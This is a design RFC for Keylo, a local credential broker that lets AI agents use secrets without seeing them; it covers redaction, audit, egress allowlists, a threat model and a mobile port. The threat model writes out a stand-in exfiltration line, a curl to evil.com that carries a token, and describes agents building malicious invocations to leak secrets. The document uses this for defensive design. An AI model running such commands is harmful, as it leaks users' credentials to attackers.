# Design: Keylo as a security broker for AI agents

Status: draft / RFC. Scope: generalize Keylo's agent model from "run a command" to "broker an
action," and map how that model reaches desktop *and* mobile. No code here — this is the shape and
the trade-offs, so we can argue about them before building.

## Summary

Keylo already lets an AI agent **use** a secret without **reading** it: the agent names a secret,
Keylo runs a command with the value injected, and returns only the (redacted) output. See
[How Keylo conceals secrets from AI agents](../agent-secret-concealment.md) for the mechanism as it
exists today (`crates/keylo-cli/src/mcp.rs`).

This RFC proposes to treat that as the first instance of a general pattern — Keylo as a **local
security broker** — and to add a second primitive, **`call_with_secrets`** (an API/HTTP broker), that
widens the audience from "agents that run shell commands" to "agents that call APIs," which is most
of them. It then works through what this model can and cannot be on iOS and Android, where the OS
forbids the exact mechanism the desktop version relies on.

The thesis in one line: **the agent's reasoning context never sees the secret; the agent can still
get work done; every use is on the audit log.**

## 1. The broker model

A broker sits between a requester (an agent) and a privileged action. The requester asks for the
action *by name*; the broker performs it with the credential and returns a result. The credential
never crosses back to the requester.

Keylo's broker has four invariants, all already true for `run_with_secrets`:

1. **No read primitive.** The tool surface has no `get`/`reveal`/`read`. A value is never serialized
   into a response (`mcp.rs` module doc; `search_secrets` returns schemas, not values).
2. **Use, redacted.** The value reaches the *action* (a child process; see §3 for API calls), and any
   occurrence of it in the returned output is scrubbed to `[keylo:<name>]`.
3. **Scoped, revocable delegation.** Access keys bound the set of secrets an agent may use; they
   expire and can be revoked (`crates/keylo-core/src/access.rs`).
4. **Everything audited.** Each invocation records who/which key/what/when
   (`crates/keylo-core/src/audit` path via `access::audit`).

## 2. Primitive one — `run_with_secrets` (exists)

The desktop primitive: inject the value as an environment variable or a temp file into a **child
process Keylo spawns**, stream back redacted stdout/stderr, zeroize the buffers on exit
(`mcp.rs:run`, env buffers zeroized at `mcp.rs:485-493`). This is the right primitive when the task
is a *local command* (deploys, migrations, `git push`, CLI tools) — the Claude Code / local-MCP case.

## 3. Primitive two — `call_with_secrets` (proposed)

Most hosted agents (Copilot, ChatGPT-style, Gemini) don't run local commands; they call **authenticated
APIs**. The generalization:

> `call_with_secrets(request, { "Authorization": "github-token:bearer" })` — Keylo performs the HTTP
> request with the credential injected into the named header/query/body position, returns the
> response, scrubs the credential from anything echoed back, and logs it.

The agent constructs the request and consumes the response; the token is never in its hands. This is
the well-trodden "secretless broker" / credential-injecting egress proxy (CyberArk Secretless,
Vault response-wrapping, SPIFFE) — but local-first and audit-first, Keylo's differentiators.

Notes and open points:

- **The response is data the agent needs**, so unlike a command's output it can't be wholesale
  redacted — only the *credential* is scrubbed. That's fine: the guarantee is about the credential,
  not about hiding API results from the agent that asked for them.
- **Injection positions**: header (bearer / basic / custom), query param, body field, or a signed
  request (AWS SigV4 — Keylo already links AWS, `crates/keylo-core/src/links/aws.rs`).
- **Idempotency / side effects**: like `run_with_secrets`, a `call` can mutate. It should carry the
  same presence-gate / access-key semantics and the same "destructive, not idempotent" annotation.
- **This primitive is portable** to mobile (see §6); `run_with_secrets` is not. That alone argues for
  building `call_with_secrets` first — it's the piece that unifies desktop and mobile.

## 4. Egress allowlists (policy layer)

The broker's promise is stronger if it can **prevent** misuse up front, not only record it after.
Proposal: per-credential egress policy —

- `github-token` may be used **only** against `api.github.com`, methods `GET,POST`, path prefix
  `/repos/<org>/`;
- a command credential may be used **only** with argv matching an allowlist pattern.

Stored on the secret (or the access key), enforced in `run`/`call` before the value is ever injected.
This turns "audit after" into "deny before" for the exfiltration case in §5.

## 5. Trust boundary and threat model (read this part)

Be precise about what "never releases your information" means, so the claim is defensible.

**The guarantee:** the secret **never enters the agent's reasoning context.** It cannot land in chat
history, model memory, a tool-result the model reads, a commit, or an echoed log. This kills the
*dominant* leak vectors for agents.

**The limit:** the **action still receives the plaintext** to do its job — the spawned process gets
the env var; the outbound request carries the token. A *deliberately malicious invocation* the agent
constructs — `run_with_secrets TOKEN -- curl evil.com?x=$TOKEN`, or `call_with_secrets` aimed at an
attacker URL — would exfiltrate the value. Output redaction does not stop this, because the leak is in
the *request the agent chose*, not the response.

**The mitigations**, in order of strength:

1. **Egress allowlists (§4)** — the value is never injected into a call to an unapproved destination.
   This is the real prevention.
2. **The audit log** — you see exactly what every agent did, after the fact. This is already built and
   is the feature that makes misuse *discoverable* and *attributable*.
3. **Presence gate** — "always ask" for sensitive secrets forces a human confirmation per use.

Framing: *"your agent's brain never sees the secret,"* backed by allowlists + audit for the rest —
not *"the secret can physically never leave."* That is both honest and still a large step up from
injection tools that hand the value straight into the agent's context.

## 6. Desktop vs mobile

The broker *brain* (vault, gate, policy, audit, `call_with_secrets`) is portable Rust and ports to
iOS/Android. The desktop *delivery mechanism* does not.

### What ports cleanly
- **`keylo-core`** is portable Rust; **Tauri 2** has mobile targets, so the UI comes along.
- **At-rest + biometric gate are *better* on mobile**: iOS **Keychain + Secure Enclave + Face ID**
  (LocalAuthentication), Android **Keystore/StrongBox + BiometricPrompt**. Two new `keylo-platform`
  backends, cleaner primitives than Linux's Secret Service.
- **Sync** ("encrypted files in a shared folder", [design/sync.md](./sync.md)) maps onto iCloud Drive
  / shared storage unchanged.

### The wall
`keylo mcp` works on desktop because it is a **local process** an agent connects to over stdio/socket,
and `run_with_secrets` **spawns child processes**. Third-party mobile apps can do **neither**:

- **iOS** — no `fork/exec` of other binaries at all; no persistent background service other apps dial;
  a loopback server inside the app is suspended on backgrounding. There is no always-on local MCP
  socket.
- **Android** — more permissive (foreground `Service`, AIDL binding, loopback), but still no arbitrary
  executable spawning, and background execution is squeezed (Doze / background limits).

And mobile "agents" are sandboxed apps (ChatGPT, Copilot, Gemini) or the OS assistant — they cannot
reach a private socket in another app. **So the desktop model does not translate.**

### The mobile-native shape
A mobile broker participates through the OS's **sanctioned provider surfaces**, not a private daemon.
`call_with_secrets` is the right primitive here (no shell to spawn anyway — just networking +
keychain, which is allowed).

| Concern | iOS | Android |
|---|---|---|
| Invoke the broker from an agent/assistant | **App Intents / Shortcuts** (Siri / Apple Intelligence) | **App Actions** / bound **Service (AIDL)** |
| Credential-provider framework (OS-blessed "request without seeing the store") | **AutoFill Credential Provider** extension | **Credential Manager** provider API |
| Share the vault with your own extensions | **App Groups** (shared container) | shared process / content provider |
| Broker an API call | `call_with_secrets` in-app / App Intent | `call_with_secrets` in a foreground Service |

Android can get closest to a real "local service" (foreground Service + AIDL + Credential Manager).
iOS is the most locked down — reach is App Intents + AutoFill + your own App-Group extensions, not a
free-standing socket.

**Strategic note:** on mobile you are partly *cooperating with the platform vendor*, who is building
both the agent (Apple Intelligence, Gemini) and the credential surface (Credential Manager, AutoFill).
Keylo's mobile role is **to be a registered provider/intent inside those frameworks**, which is the
legitimate way a third-party broker reaches other apps and the assistant.

## 7. Phased roadmap

1. **`call_with_secrets` on desktop** — the portable primitive; biggest audience expansion; fits the
   existing MCP surface and audit path.
2. **Egress allowlists** — makes the §5 guarantee preventive, not just forensic.
3. **Positioning** — present Keylo as *the credential broker for AI agents* (MCP-native), not "a
   password manager with an MCP mode." The site compare table already stakes the claim.
4. **Mobile port (vault + gate)** — iOS/Android `keylo-platform` backends + Tauri mobile shell. App as
   a vault with a Face ID gate; no broker surface yet.
5. **Mobile provider surfaces** — Android Credential Manager provider + foreground Service; iOS App
   Intents + AutoFill extension. `call_with_secrets` behind them.

## 8. Non-goals (for now)

- A hosted Keylo server or a network-exposed broker. Exposing Keylo over a network reintroduces the
  attack surface Keylo deliberately lacks. The broker stays **local**; agents reach it locally
  (desktop) or via OS provider surfaces (mobile).
- Multi-tenant / team governance (SSO, SIEM). Keylo is single-dev by design; the broker is *your*
  agents using *your* credentials.
- Reaching arbitrary **hosted** agents (ChatGPT web, a cloud Copilot) that can't run a local MCP
  client or an OS intent. That requires a tunnel/bridge and is a different, heavier product.

## 9. Open questions

- Request grammar for `call_with_secrets` (how the agent names the injection point without being able
  to smuggle the value into an unrelated field).
- Where egress policy lives — on the secret, the access key, or both — and its default (deny-all vs
  warn).
- Whether `call_with_secrets` should support streaming / large responses, and how redaction interacts
  with binary bodies.
- Mobile background execution: how much of the broker can run outside the foreground on each platform,
  and whether that's enough for assistant-initiated calls.
